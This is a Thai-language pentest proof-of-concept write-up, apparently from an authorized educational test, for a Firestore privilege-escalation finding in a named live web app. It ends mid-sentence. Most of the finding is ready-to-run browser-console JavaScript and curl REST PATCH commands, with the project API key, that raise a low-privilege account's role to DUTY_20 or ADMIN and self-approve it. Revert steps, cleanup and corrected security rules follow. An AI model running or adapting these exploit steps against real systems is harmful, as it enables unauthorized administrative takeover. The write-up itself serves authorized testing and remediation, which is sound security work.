**📝 บันทึกจากการรีวิว (adversarial):** สิ่งที่แก้/เพิ่มในรอบ adversarial review นี้ (ไม่ได้รันอะไรกับ live — อิงข้อเท็จจริงที่ให้มา + อ่าน F:\\Code\\try-Hack\\report\\firestore.rules ซึ่งตรงกับเลขบรรทัดที่อ้าง): [เทคนิคถูกต้อง] (1) ยืนยัน API ของ compat SDK v10.12.2 ถูกต้อง: firebase.firestore()/firebase.auth(), DocumentReference.get({source:'server'}) และ Query.get({source:'server'}) ใช้ได้จริง, copy() และ top-level await ของ DevTools ใช้ได้; REST path '(default)' และ pageSize/key ถูกต้อง. (2) เพิ่มคำเตือนว่า source:'server' โยน 'unavailable' เมื่อออฟไลน์ (อย่าสับสนกับ permission-denied). [vuln-vs-safe] (3) เพิ่ม POSITIVE CONTROL อย่างชัดเจน (users/{ownUid} get ใน Step 0 + forcePlan[own] ใน Probe D) เพื่อแยก 'isolation ปลอดภัย' ออกจาก 'ทุกอย่างถูกปฏิเสธเพราะบัญชี/คอนฟิกพัง' — และแก้ความเข้าใจผิดสำคัญ: สำหรับ PATROL_MOBILE การ 'list users สถานีตัวเอง' จะถูกปฏิเสธด้วย 'แม้ระบบปลอดภัย' (กฎอนุญาตเฉพาะ own-doc) จึง 'ไม่' ใช้ own-station users list เป็น control. (4) ย้ำว่า denied ของ bare list (Probe A) และ filtered query (Probe B) เป็นผลกำกวมของ query-shape ไม่ใช่ isolation ต้องยืนยันด้วย direct get (Probe C). [safety] (5) PoC เป็น read-only ทั้งหมด ยกเว้น Step 7 ที่ย้ายไป Emulator/staging; ลด pageSize ของ REST (10/5) และ limit หลักฐาน 2-3 เอกสารเพื่อ minimally invasive; เพิ่มทางเลือก revoke token ด้วยการเปลี่ยนรหัสผ่านใน cleanup. [false positives] (6) เพิ่มการแยก 'empty (inconclusive)' ออกจาก 'throw (denied)' ในโค้ด Probe B/D; (7) ยกประเด็น field-name ambiguity (station vs unitId vs unitCode) เป็น precondition + FP #5/#13 และให้ Step 0 พิมพ์ทุกฟิลด์สถานีเพื่อยืนยันก่อน; (8) ชี้ว่า audit อาจไม่มีฟิลด์ station -> empty = inconclusive (FP #12); (9) เพิ่ม FP #11 ว่า positive control ที่ล้มเหลว != ปลอดภัย. [completeness] (10) เพิ่ม Probe E2 (REST แบบไม่ส่ง Authorization) เพื่อวัดว่าข้อมูลเปิดสาธารณะหรือไม่ ตามที่บริบทชี้ (REST read ไม่ล็อกอิน) — ถ้า 200 = ยกระดับ severity เป็น public exposure; (11) severity คง Critical และเพิ่มเงื่อนไขยกระดับ. [confidence] ปรับจาก 'สูง' เป็น 'medium' อย่างมีเหตุผล: วิธีทดสอบมั่นใจสูง แต่การมีอยู่จริงบน live ขึ้นกับกฎที่ deploy ซึ่ง 'ยังไม่เคยเห็น' — หลักฐานฝั่ง client (ไม่มี backend + กรอง client-side + ไฟล์ rules เป็น 'ที่เสนอเพื่อปิด F-01..F-05') หนุนหนักว่าน่าจะมีจริง แต่ยืนยันได้ด้วยการรัน Probe จริงเท่านั้น. ข้อสังเกตบริบท: report/ มีแต่ firestore.rules (เป็นกฎที่เสนอ ไม่ใช่ที่ deploy) ไม่มีไฟล์ JS ในรีโป ชื่อคอลเลกชัน/ฟิลด์ในคำสั่งจึงอิงสคีมาที่โจทย์ระบุ ผู้ทดสอบต้องยืนยันชื่อฟิลด์จริงอีกครั้งจากผล Step 0.

---

## F-02 — Privilege Escalation via self-write to users/{uid} — low-priv client may set its own role/active/approvedBy because firestore.rules do not pin server-trusted fields (bypasses FR-106 DUTY_20 approval)

| | |
|---|---|
| **ความรุนแรง** | 🔴 Critical (if confirmed). Impact = full privilege escalation PATROL_MOBILE -> ADMIN and self-approval bypassing FR-106. Likelihood is conditional on firestore.rules, which is unverified from client-side evidence alone — see confidence. |
| **ประเภท** | Broken Access Control / Privilege Escalation (OWASP A01:2021) — Firestore security-rules mass-assignment of server-trusted fields (role, active, approvedBy) on a client-written users/{uid} document; no backend, so firestore.rules is the sole control. |
| **ความมั่นใจ** | Medium. หลักฐานที่มีเป็น client-side ล้วน ๆ (rtm-firebase.js ~699 signup set, ~746 approval set) ซึ่งยืนยันได้แค่ว่า 'ไคลเอนต์พยายามเขียน' role/active/approvedBy เท่านั้น — ไม่ได้พิสูจน์ว่าเซิร์ฟเวอร์ยอมรับ ช่องโหว่จะมีจริงก็ต่อเมื่อ firestore.rules ของ match /users/{uid} ไม่ได้ pin ฟิลด์เหล่านี้ ซึ่ง 'ยังไม่ได้อ่าน' จุดที่เพิ่มน้ำหนักให้สงสัย: ไม่มี custom backend เลย ดังนั้น rules คือด่านเดียว และโค้ด approval ทำฝั่ง client. จุดที่อาจทำให้ไม่เป็นช่องโหว่: rules อาจ pin ฟิลด์ไว้เรียบร้อย (เป็นแพตเทิร์นที่ถูกต้องและพบได้ทั่วไป) จะเลื่อนเป็น High ได้ทันทีถ้าอ่าน firestore.rules แล้วพบว่า match /users/{uid} ไม่มีเงื่อนไข request.resource.data.role == resource.data.role (ฯลฯ) หรือถ้า Step 2/3 ได้ write RESOLVED จริง |

**วัตถุประสงค์:** พิสูจน์ว่าบัญชีสิทธิ์ต่ำ (PATROL_MOBILE) สามารถเขียนทับเอกสารของตัวเองที่ users/{uid} เพื่อ (ก) ยกระดับ role เป็นค่าสิทธิ์สูงกว่า และ/หรือ (ข) ตั้ง active:true + approvedBy เป็น uid ของตัวเอง ได้โดยตรงผ่าน Firestore โดยไม่ผ่านการอนุมัติของ ร้อยเวร20 (DUTY_20) ตาม FR-106 เป้าหมายคือยืนยันว่า firestore.rules ที่ match /users/{uid} ไม่ได้ pin ฟิลด์ role/active/approvedBy ไว้ สำคัญ: การทดสอบต้องใช้ 'ค่า role จริงที่สูงกว่า' (ไม่ใช่ค่า sentinel สุ่ม) เพราะ rules อาจ validate enum ของ role ทำให้ค่าขยะถูกปฏิเสธด้วยเหตุผลผิด (false-negative) ทดสอบบนบัญชีทดสอบของผู้ทดสอบเองเท่านั้น เปลี่ยนค่าในช่วงสั้นสุดและย้อนคืนทันที เอกสารนี้เป็นการ 'เขียน PoC' เท่านั้น ห้ามรันกับระบบจริง

**เงื่อนไขก่อนทดสอบ (Preconditions):**
- บัญชีทดสอบที่อาจารย์จัดให้ ต้องเป็น role สิทธิ์ต่ำ โดยอุดมคติคือ PATROL_MOBILE และ active ต้องเป็นสถานะเริ่มต้น (ไม่ใช่ ADMIN/STATION_CMD/DEPUTY_CMDR และไม่ควร active:true อยู่ก่อน ไม่งั้นจะพิสูจน์ escalation/approval-bypass ไม่ได้)
- หนังสืออนุญาตเป็นลายลักษณ์อักษรจากอาจารย์ (authorized educational pentest); การเขียนจำกัดเฉพาะเอกสาร users/{uid} ของบัญชีผู้ทดสอบเองเท่านั้น
- ล็อกอินเว็บแอป https://police-rtm62-cr.web.app/ สำเร็จ และเปิด Chrome DevTools > Console ได้
- ยืนยันว่า global firebase SDK พร้อม (v10.12.2 compat): พิมพ์ typeof firebase, typeof firebase.firestore, typeof firebase.auth().currentUser ใน console แล้วไม่ error และ currentUser ไม่เป็น null
- ปิดแท็บแอปอื่นทั้งหมดก่อน เพื่อไม่ให้ onSnapshot listener ทำงานกับสถานะยกระดับชั่วคราว และห้าม reload/navigate ระหว่างสถานะยกระดับ
- จะ CAPTURE เอกสารเดิมทั้งก้อนใน Step 1 เพื่อย้อนคืน — ห้ามล้างตัวแปรนั้นจนกว่าจะย้อนค่าและยืนยันจากเซิร์ฟเวอร์เสร็จ
- ทราบชื่อฟิลด์จริงจาก schema: role, active, approvedBy, station (ระวัง field-name mismatch — ยืนยันจากเอกสารจริงใน Step 1 ก่อนอ้างอิง)
- (เร็วสุด/ไม่ต้องเขียนระบบจริงเลย) ถ้ามีสิทธิ์เข้าถึง repo ให้เปิด firestore.rules ที่ match /users/{uid} อ่านยืนยันว่า role/active/approvedBy ถูก pin หรือไม่ ก่อนลง live-write PoC

**เครื่องมือ:**
- Chrome DevTools Console (วิธีหลัก — ใช้ firebase.firestore() / firebase.auth() ของแอปโดยตรง, SDK v10 compat)
- curl (ยืนยันว่าตัวบล็อกคือ 'rules' ไม่ใช่ UI client — ยิง Firestore REST PATCH ด้วย ID token)
- Burp Suite Repeater (ทางเลือก — replay REST PATCH ที่แก้ role แล้วดู 200 vs 403)
- Firebase Emulator Suite + @firebase/rules-unit-testing (สำหรับ re-verify หลังแก้ rules; ไม่ยิงระบบจริง)
- (แนะนำสุด) การอ่านไฟล์ firestore.rules ตรง ๆ จาก repo เพื่อยืนยันสาเหตุรากโดยไม่ต้องเขียนอะไรลงระบบจริง

**ขั้นตอน:**

**1. ตรวจ environment และ CAPTURE เอกสารเดิมทั้งก้อน (authoritative baseline สำหรับย้อนคืน). ยืนยันว่าบัญชีเป็น role สิทธิ์ต่ำจริง มิฉะนั้น STOP**

```js
// DevTools Console on https://police-rtm62-cr.web.app/ (logged in as LOW-priv test account)
if (typeof firebase === 'undefined' || !firebase.firestore || !firebase.auth().currentUser) {
  throw new Error('SDK/auth not ready — stop, re-login, confirm compat SDK global');
}
const db  = firebase.firestore();
const uid = firebase.auth().currentUser.uid;
const ref = db.collection('users').doc(uid);

const snap = await ref.get({ source: 'server' });   // server truth, not cache
if (!snap.exists) { throw new Error('users/'+uid+' does not exist — wrong account/collection'); }
window.__POC_ORIGINAL__ = snap.data();               // full original doc for revert
console.log('UID          :', uid);
console.log('field names  :', Object.keys(window.__POC_ORIGINAL__));   // confirm role/active/approvedBy/station exist (watch for name mismatch)
console.log('BEFORE role  :', window.__POC_ORIGINAL__.role);
console.log('BEFORE active:', window.__POC_ORIGINAL__.active);
console.log('ORIGINAL DOC :', JSON.stringify(window.__POC_ORIGINAL__));
```

_ผลที่ควรเห็น:_ role ต้องเป็นค่าสิทธิ์ต่ำ (เช่น 'PATROL_MOBILE'). ถ้า role เป็น ADMIN/STATION_CMD/DEPUTY_CMDR หรือ active:true อยู่แล้ว ให้ STOP — บัญชีผิด พิสูจน์ escalation/approval-bypass ไม่ได้ (false positive). ยืนยันว่า field names ตรงกับ schema (role/active/approvedBy); ถ้าชื่อไม่ตรง ให้แก้ให้ตรงก่อนทดสอบ

**2. ทดสอบ pinning ของ 'role' แบบเด็ดขาด — เขียน role เป็น 'ค่าสิทธิ์จริงที่สูงกว่า' (เช่น 'DUTY_20' ซึ่งเป็นการยกระดับขั้นต่ำที่พิสูจน์ escalation ได้แล้ว) ** ห้ามใช้ค่า sentinel สุ่ม ** เพราะถ้า rules validate enum ของ role ค่าขยะจะถูกปฏิเสธด้วยเหตุผลผิด (false-negative = ดูเหมือนปลอดภัยทั้งที่ไม่). อ่านยืนยันจากเซิร์ฟเวอร์ แล้วย้อนคืนเฉพาะเมื่อเขียนสำเร็จ**

```js
const PROBE_ROLE = 'DUTY_20';   // real higher-priv value; minimal escalation that still proves the point
if (PROBE_ROLE === window.__POC_ORIGINAL__.role) throw new Error('probe value equals current role — pick a different higher role');
let wrote = false;
try {
  await ref.update({ role: PROBE_ROLE });
  wrote = true;
  const after = await ref.get({ source: 'server' });   // confirm SERVER accepted, not local latency-compensation
  console.log('ROLE PROBE: write RESOLVED; server role =', after.data().role,
              '=> VULNERABLE if ==', PROBE_ROLE, '(rules did NOT pin role)');
} catch (e) {
  console.log('ROLE PROBE: write REJECTED -> code =', e.code, '| msg =', e.message);
  console.log('  SECURE only if code === "permission-denied". If value-validation error, retry with another VALID role to distinguish pin vs enum-validation.');
} finally {
  if (wrote) {
    await ref.set(window.__POC_ORIGINAL__);            // full-doc restore (removes any stray field, restores role)
    const chk = await ref.get({ source: 'server' });
    console.log('ROLE PROBE revert -> server role =', chk.data().role, '(must equal original)');
  }
}
```

_ผลที่ควรเห็น:_ VULNERABLE: 'write RESOLVED' และ server role == 'DUTY_20'. SECURE: 'write REJECTED' โดย e.code === 'permission-denied' โดยเฉพาะ. ข้อควรระวัง: ถ้า reject ด้วย validation (ไม่ใช่ permission-denied) อย่าสรุปว่าปลอดภัย — rules อาจ validate enum แต่ไม่ pin; การเขียนค่า role จริงอีกค่าหนึ่งที่ valid จะช่วยแยกแยะ. หลังขั้นนี้ server role ต้องกลับเป็นค่าเดิมเสมอ

**3. ทดสอบ FR-106 approval-bypass แยกจาก role (ดัก partial-fix): โดย 'ไม่แตะ role' เขียนเฉพาะ active:true + approvedBy = uid ของตัวเอง — เพราะ role อาจถูก pin แต่ active/approvedBy ไม่ถูก pin (หรือกลับกัน) ต้องทดสอบแต่ละฟิลด์แยก**

```js
let wrote2 = false;
try {
  await ref.update({ active: true, approvedBy: uid });   // self-approve, role untouched
  wrote2 = true;
  const after = await ref.get({ source: 'server' });
  console.log('APPROVAL PROBE: server active =', after.data().active,
              '| approvedBy =', after.data().approvedBy,
              '| self-approved?', after.data().approvedBy === uid,
              '=> FR-106 BYPASS if active:true & approvedBy==uid');
} catch (e) {
  console.log('APPROVAL PROBE: REJECTED -> code =', e.code, '| msg =', e.message);
} finally {
  if (wrote2) {
    await ref.set(window.__POC_ORIGINAL__);
    const chk = await ref.get({ source: 'server' });
    console.log('APPROVAL PROBE revert -> active =', chk.data().active, '| approvedBy =', chk.data().approvedBy);
  }
}
```

_ผลที่ควรเห็น:_ VULNERABLE (FR-106 bypass): server active==true และ approvedBy == uid ของผู้ทดสอบ โดยไม่ผ่าน DUTY_20. SECURE: REJECTED ด้วย code === 'permission-denied'. ขั้นนี้สำคัญเพราะพิสูจน์ approval-bypass ได้แม้ role จะถูก pin ใน Step 2

**4. (ทางเลือก — invasive สูงสุด; ข้ามได้ถ้า Step 2 หรือ 3 เป็น VULNERABLE แล้ว) สาธิตผลกระทบเต็มรูปแบบตามคำกล่าวอ้างของ finding: role='ADMIN' + active:true + approvedBy=uid ในคราวเดียว อ่านยืนยันจากเซิร์ฟเวอร์ แล้ว REVERT เต็มทันที. หมายเหตุ: การยกระดับเพียง 1 ขั้น (Step 2) ก็พิสูจน์ช่องโหว่แล้ว — ทำ ADMIN เฉพาะเมื่อจำเป็นต่อรายงาน และต้องปิดแท็บอื่น ห้าม reload/ใช้ฟีเจอร์ admin ระหว่างสถานะนี้**

```js
let esc = false;
try {
  await ref.update({ role: 'ADMIN', active: true, approvedBy: uid });
  esc = true;
  const after = await ref.get({ source: 'server' });
  console.log('FULL ESCALATE server:', after.data().role, after.data().active, after.data().approvedBy, '(approvedBy==uid?', after.data().approvedBy===uid, ')');
} catch (e) {
  console.log('FULL ESCALATE REJECTED -> code =', e.code, '| msg =', e.message);
} finally {
  if (esc) {
    await ref.set(window.__POC_ORIGINAL__);            // no-merge full restore removes ADMIN/active/approvedBy additions
    const chk = await ref.get({ source: 'server' });
    console.log('FULL ESCALATE revert ->', chk.data().role, chk.data().active, '| approvedBy:', chk.data().approvedBy);
  }
}
```

_ผลที่ควรเห็น:_ VULNERABLE: server role='ADMIN', active=true, approvedBy==uid; จากนั้นบรรทัด revert แสดงค่าเดิมกลับคืน. SECURE: 'FULL ESCALATE REJECTED' code='permission-denied' และไม่มีการเปลี่ยนแปลง

**5. ยืนยันว่าตัวควบคุมคือ 'rules' ไม่ใช่โค้ด client (ทางเลือก แนะนำ): mint ID token อายุสั้น แล้วยิง Firestore REST PATCH ด้วย updateMask เฉพาะ role+active. ** REDACT ID token ทุกครั้งในหลักฐาน ** (เป็น credential จริง ~1 ชม.). apiKey/projectId เป็น public-by-design**

```bash
// 1) In Console — copy a short-lived ID token (REDACT in any screenshot):
copy(await firebase.auth().currentUser.getIdToken());
console.log('UID =', firebase.auth().currentUser.uid, '| token copied (REDACT before sharing)');

// 2) In a terminal set vars (token NOT a secret to commit; paste then redact):
// PROJECT=police-rtm62-cr; APIKEY=AIzaSyAjLO8ryp2-UM7_dLJ9KbPCsNYzk_f-HSc; UID=<your-uid>; TOKEN=<paste-then-redact>
// BASE="https://firestore.googleapis.com/v1/projects/$PROJECT/databases/(default)/documents/users/$UID"
//
// curl -s -w '\nHTTP %{http_code}\n' -X PATCH \
//   "$BASE?updateMask.fieldPaths=role&updateMask.fieldPaths=active&key=$APIKEY" \
//   -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
//   --data '{"fields":{"role":{"stringValue":"DUTY_20"},"active":{"booleanValue":true}}}'
```

_ผลที่ควรเห็น:_ VULNERABLE: HTTP 200 และ body สะท้อน role=DUTY_20, active=true. SECURE: HTTP 403 พร้อม status PERMISSION_DENIED. (Burp: ส่ง PATCH เดียวกันเข้า Repeater แก้ role แล้ว replay — 200=vulnerable, 403 PERMISSION_DENIED=secure). ถ้าได้ 200 ต้องย้อนค่าใน Step 6

**6. CLEANUP บังคับ (PoC นี้มีการเขียน): ถ้า Step 5 ได้ 200 ให้ PATCH role/active กลับเป็นค่าเดิมที่ capture ไว้; จากนั้นถือ set(ORIGINAL) จาก Console เป็นการคืนค่าทางการสุดท้ายและตรวจยืนยันทุกฟิลด์จากเซิร์ฟเวอร์ แล้ว signOut เพื่อยกเลิก session**

```js
// If Step 5 returned 200, REST-revert first (use CAPTURED original values):
// curl -s -w '\nHTTP %{http_code}\n' -X PATCH \
//   "$BASE?updateMask.fieldPaths=role&updateMask.fieldPaths=active&key=$APIKEY" \
//   -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
//   --data '{"fields":{"role":{"stringValue":"<ORIGINAL_role>"},"active":{"booleanValue":<ORIGINAL_active>}}}'
//
// Authoritative restore + verify (Console):
await db.collection('users').doc(uid).set(window.__POC_ORIGINAL__);
const final = await db.collection('users').doc(uid).get({ source: 'server' });
console.log('FINAL STATE:', JSON.stringify(final.data()));
console.log('MATCH ORIGINAL?', JSON.stringify(final.data()) === JSON.stringify(window.__POC_ORIGINAL__));
// Invalidate copied token / session, then clear evidence var:
await firebase.auth().signOut();
delete window.__POC_ORIGINAL__;
```

_ผลที่ควรเห็น:_ FINAL STATE ต้องเท่ากับ ORIGINAL DOC จาก Step 1 ทุกฟิลด์ (MATCH ORIGINAL? = true). หมายเหตุ: ถ้า rules ปลอดภัย การ set(ORIGINAL) จะเป็น no-op หรืออาจถูกปฏิเสธ (ก็ไม่เป็นไร เพราะไม่มีอะไรเปลี่ยน). ถ้าคืนค่าไม่สำเร็จ หยุดและติดต่ออาจารย์ทันที


**❌ ผลเมื่อมีช่องโหว่:** ช่องโหว่มีจริงเมื่อ: (Console) await ของ update/set RESOLVED และ get({source:'server'}) ยืนยันว่า server role ถูกยกระดับ (เช่น 'DUTY_20' หรือ 'ADMIN') และ/หรือ active==true พร้อม approvedBy == uid ของผู้ทดสอบเอง; (REST/Burp) HTTP 200 พร้อม body ที่สะท้อนค่าที่ยกระดับ. อย่างน้อยหนึ่งใน Step 2 (role pin), Step 3 (active/approvedBy = FR-106 bypass), Step 4 (ADMIN เต็ม) ที่ RESOLVED ก็ยืนยันว่า firestore.rules ไม่ได้ pin ฟิลด์นั้น — ผู้ใช้สิทธิ์ต่ำยกระดับตัวเองและ/หรือข้ามการอนุมัติ DUTY_20 (FR-106) ได้. เกณฑ์ชี้ขาดคือค่าที่ 'อ่านจากเซิร์ฟเวอร์' เปลี่ยนไป ไม่ใช่การกระพริบของ UI/listener

**✅ ผลเมื่อปลอดภัย:** ระบบปลอดภัยเมื่อ: ทุก write ที่พยายามเปลี่ยนค่าเป็น 'ค่าจริงที่ต่างจากเดิม' ถูกปฏิเสธด้วย FirebaseError ที่ code === 'permission-denied' ('Missing or insufficient permissions.') และค่าบนเซิร์ฟเวอร์ไม่เปลี่ยน; (REST/Burp) HTTP 403 status PERMISSION_DENIED. ข้อสำคัญสองข้อ: (1) ต้องเป็น permission-denied/403 โดยเฉพาะ — error ชนิด unavailable/failed-precondition/offline/network/invalid-argument ไม่นับว่าปลอดภัย; (2) ถ้าการ reject เป็น validation (เช่น invalid-argument เพราะ role ไม่อยู่ใน enum) อย่าสรุปว่าปลอดภัย ต้องทดสอบด้วยค่า role จริงอีกค่าเพื่อแยก pin ออกจาก enum-validation. 'ปลอดภัย' ที่แท้จริงต้องผ่านทั้ง role, active, และ approvedBy แยกกัน (partial fix ไม่นับ)

**หลักฐานที่ต้องเก็บ:**
- สกรีนช็อต Console: BEFORE role/active + field names (Step 1), ผลที่อ่านจากเซิร์ฟเวอร์ของแต่ละ probe (Step 2/3/4), และบรรทัด revert/FINAL STATE + 'MATCH ORIGINAL? true' — ให้มีนาฬิกา/เวลาในภาพ
- REST: เทอร์มินัลที่แสดง HTTP 200 (vulnerable) หรือ HTTP 403 PERMISSION_DENIED (secure) พร้อม response body
- ** ปิดบัง (black bar) ID token / Authorization: Bearer ทั้งค่าเสมอ ** (credential ใช้ได้จริง ~1 ชม.); apiKey/projectId เป็น public-by-design จะปิดด้วยก็ได้
- ** redact PII ในเอกสาร users (name, email, เบอร์โทร) ** และมาสก์ uid บางส่วน; ถ้าเห็นข้อมูลผู้ใช้คนอื่น ให้ขีดดำ name/email/phone
- timestamp ที่แม่นยำของจังหวะ escalate และ revert เพื่อพิสูจน์ว่าหน้าต่างสถานะยกระดับสั้นสุดและผูกกับ audit trail
- ถ้าแอปเขียน audit doc อัตโนมัติระหว่างทดสอบ ให้บันทึกไว้ — ** ห้ามลบ audit ** (การลบ/ปิด log ที่บันทึกการกระทำของตนเองเป็นสิ่งต้องห้าม)
- (ถ้าอ่าน repo ได้) เวอร์ชัน/แฮชของ firestore.rules ที่ match /users/{uid} เพื่อผูกผลลัพธ์กับ ruleset ชุดนั้น — และเป็นหลักฐานยืนยันสาเหตุรากที่ตรงที่สุด

**🧹 การคืนค่า (Cleanup):** บังคับทำ (PoC นี้เขียนข้อมูล แม้จะสั้น): 1) ย้อนคืนทันทีด้วย full-doc set ของต้นฉบับ: await db.collection('users').doc(uid).set(window.__POC_ORIGINAL__) — set() แบบไม่ merge จะลบฟิลด์ที่เพิ่ม (เช่น approvedBy) และคืน role/active เดิม. ควร revert ภายในบล็อก finally ของแต่ละ step ที่เขียนสำเร็จอยู่แล้ว 2) ตรวจยืนยันจากเซิร์ฟเวอร์: get({source:'server'}) แล้วเทียบ FINAL STATE === ORIGINAL DOC ทุกฟิลด์ (MATCH ORIGINAL? = true) 3) ถ้าใช้เส้นทาง REST และได้ 200 ให้ REST-revert role/active ด้วยค่าที่ capture ไว้ แต่ถือ set(ORIGINAL) จาก Console เป็นการคืนค่าทางการสุดท้าย 4) firebase.auth().signOut() เพื่อยกเลิก session และทำให้ ID token ที่ copy มาใช้งานร่วม session ไม่ได้ (โทเคนหมดอายุเองใน ~1 ชม. ไม่สามารถ revoke ได้ด้วยตนเอง) 5) delete window.__POC_ORIGINAL__ 6) แจ้งอาจารย์พร้อมเวลาที่ escalate/revert และระบุ audit doc ที่ระบบอาจเขียนอัตโนมัติ (** ไม่ลบ audit **). ** ห้าม ** แตะเอกสารผู้ใช้จริงคนอื่น, ห้าม mass update, ห้าม delete ข้อมูลจริง. หากฟิลด์ใดคืนค่าไม่ได้ (เช่น set ถูกปฏิเสธหลัง escalate) ให้หยุดและติดต่ออาจารย์ทันที พร้อมค่า ORIGINAL ที่ capture ไว้

**⚠️ กับดัก False-Positive/Negative:** ["[แก้ไขจากดราฟต์] ค่า sentinel ทำให้เกิด false-NEGATIVE: ถ้า rules validate role in [enum] ค่าขยะ 'ZZZ_POC_SENTINEL' จะถูกปฏิเสธด้วย invalid-argument แม้ role จะ 'ไม่ถูก pin' และค่า 'ADMIN' จริงจะเขียนได้ จึงต้องทดสอบด้วยค่า role จริงที่สูงกว่าเสมอ และตีความ reject เฉพาะ permission-denied ว่าปลอดภัย","เริ่มจาก role ผิด: ถ้าบัญชีเป็น ADMIN หรือ active:true อยู่แล้ว การเขียน 'สำเร็จ' ไม่พิสูจน์อะไร ต้องเริ่มจาก role ต่ำ/ไม่ active","No-op write: rules มักอนุญาตเมื่อ request.resource.data.role == resource.data.role การเขียนค่าเดิมซ้ำอาจผ่านแม้ระบบปลอดภัย จึงต้องเขียนค่าที่ต่างจากเดิมเสมอ (เช็คใน Step 2 ด้วย guard)","ภาพลวงจาก local cache/latency-compensation: UI/listener อาจเห็นค่าใหม่ก่อนเซิร์ฟเวอร์ตอบ หลักฐานคือ promise ที่ await แล้ว RESOLVE + get({source:'server'}) ยืนยัน ส่วน REJECT ด้วย permission-denied = ปลอดภัย แม้ UI จะกระพริบ","อ่าน error ผิดชนิด: unavailable/failed-precondition/offline/network/invalid-argument != permission-denied เฉพาะ permission-denied (REST 403 PERMISSION_DENIED) เท่านั้นที่พิสูจน์ว่า rules บล็อก","Partial fix: role อาจถูก pin แต่ active/approvedBy ไม่ (หรือกลับกัน) จึงเพิ่ม Step 3 ทดสอบ active+approvedBy แยกจาก role — การสรุป 'ปลอดภัย' หลังทดสอบแค่ role อาจพลาด FR-106 bypass","revert ที่ปฏิเสธ: ถ้า escalate สำเร็จแต่ rules ไม่ให้ลด role กลับ (เช่น ให้ยกขึ้นได้แต่ลดลงไม่ได้) การ set(ORIGINAL) อาจ fail — ต้องเช็ค MATCH ORIGINAL? และถ้าไม่ตรงให้หยุด+แจ้งอาจารย์ทันที (เหตุผลที่ควรอ่าน firestore.rules ก่อน)","กฎให้ผู้ดูแลเขียนได้: ถ้าบัญชีทดสอบบังเอิญถือ STATION_CMD+/ADMIN ที่ rules อนุญาตให้เขียน user doc ได้ จะได้ false positive ต้องใช้ PATROL_MOBILE เป้าหมายคือ doc ของตัวเองเท่านั้น","UI บล็อก != ปลอดภัย: แอปซ่อนปุ่มเป็น client-side control ต้องยิงผ่าน Console/REST ให้ถึง rules ตรง ๆ","field-name mismatch: ยืนยันชื่อฟิลด์จริง (Object.keys ใน Step 1) ว่าเป็น station ไม่ใช่ stationId ฯลฯ ก่อนอ้างอิง มิฉะนั้น write อาจ 'เพิ่มฟิลด์ใหม่' แทนที่จะแก้ของเดิม ทำให้ตีความผลผิด","create vs update: แม้ update ถูก pin เส้นทาง signup create (set ~line 699) อาจยอมให้บัญชีใหม่ตั้ง role/active เองได้ ควรทดสอบ create path ด้วยบัญชี throwaway แต่ต้องได้รับอนุญาตจากอาจารย์และลบบัญชีหลังทดสอบ (ไม่รวมใน PoC หลักเพื่อความ minimally-invasive)"]

**🛠️ เชื่อมกับการแก้ไข:** สาเหตุราก: กฎใน match /users/{uid} (ทั้ง update และ create) ไม่ได้ pin ฟิลด์ที่เซิร์ฟเวอร์ต้องควบคุม ทำให้โค้ด client ที่ set()/update() เอง (rtm-firebase.js ~699 signup, ~746 approval) เขียน role/active/approvedBy ได้อิสระ. แก้ใน firestore.rules: (a) self-update ห้ามเปลี่ยนฟิลด์สิทธิ์ โดยบังคับ request.resource.data.X == resource.data.X สำหรับ role, active, approvedBy, station, unitId, unitCode, subRole; (b) อนุญาตเปลี่ยน role/active/approvedBy เฉพาะเมื่อผู้เขียนเป็น DUTY_20 ขึ้นไป (ตรวจผ่าน get(/databases/$(database)/documents/users/$(request.auth.uid)).data.role) และอยู่ในสถานี/อำนาจตน (ผูกกับ NFR-21) = ย้าย logic FR-106 ไปบังคับฝั่งเซิร์ฟเวอร์; (c) create (signup) บังคับ default ปลอดภัย: active == false, role == 'PATROL_MOBILE', approvedBy == null, request.auth.uid == uid; (d) ห้ามเชื่อ role/active ที่ client ส่งมา. ตัวอย่าง: match /users/{uid} { allow update: if request.auth.uid == uid && request.resource.data.role == resource.data.role && request.resource.data.active == resource.data.active && request.resource.data.approvedBy == resource.data.approvedBy && request.resource.data.station == resource.data.station && request.resource.data.unitId == resource.data.unitId && request.resource.data.unitCode == resource.data.unitCode && request.resource.data.subRole == resource.data.subRole; allow update: if get(/databases/$(database)/documents/users/$(request.auth.uid)).data.role in ['DUTY_20','STATION_CMD','DEPUTY_CMDR','ADMIN'] /* + ตรวจ station/อำนาจ */; allow create: if request.auth.uid == uid && request.resource.data.active == false && request.resource.data.role == 'PATROL_MOBILE' && (!('approvedBy' in request.resource.data) || request.resource.data.approvedBy == null); }. Re-verify: Firebase Emulator Suite + @firebase/rules-unit-testing — assertFails() เมื่อ PATROL แก้ role ของตัวเองเป็น DUTY_20/ADMIN หรือ active:true หรือ approvedBy:self, assertSucceeds() เมื่อ DUTY_20 อนุมัติ user pending ในสถานีเดียวกัน, assertFails() เมื่อ create มี active:true/role!=PATROL_MOBILE; รันด้วย firebase emulators:exec --only firestore "npm test" แล้วรัน PoC Step 2/3/4 ซ้ำกับระบบจริง ต้องได้ permission-denied/403 ครบทุกฟิลด์

**📝 บันทึกจากการรีวิว (adversarial):** เอกสารนี้เป็นการ 'เขียน PoC' เท่านั้น ไม่ได้รันคำสั่งใด ๆ กับ police-rtm62-cr / firestore.googleapis.com / ระบบจริง (ตามข้อบังคับความปลอดภัย). สิ่งที่แก้จากดราฟต์และเหตุผล: (1) [แก้บั๊ก logic สำคัญ] เปลี่ยน sentinel-probe ('ZZZ_POC_SENTINEL') เป็นการทดสอบด้วย 'ค่า role จริงที่สูงกว่า' (DUTY_20) — sentinel เสี่ยง false-negative เพราะ rules มักมี enum-validation ที่จะปฏิเสธค่าขยะด้วย invalid-argument แม้ role จะไม่ถูก pin ทำให้สรุปผิดว่า 'ปลอดภัย'; เพิ่มคำเตือนให้แยก permission-denied ออกจาก validation error. (2) [แก้ safety/correctness] guard การ revert ให้ทำเฉพาะเมื่อเขียนสำเร็จ (if wrote) — ดราฟต์ revert ใน finally แบบไม่มีเงื่อนไข ทำให้มี no-op write ส่วนเกินที่อาจ throw และรบกวนการอ่านผล. (3) [เพิ่ม completeness] เพิ่ม Step 3 ทดสอบ active+approvedBy 'แยกจาก role' เพื่อดัก partial-fix (role pin แต่ FR-106 ยัง bypass ได้ หรือกลับกัน). (4) [ลด invasiveness] ลดการยกระดับขั้นต่ำเป็น DUTY_20 (1 ขั้นก็พิสูจน์ escalation ได้) และทำ Step ADMIN 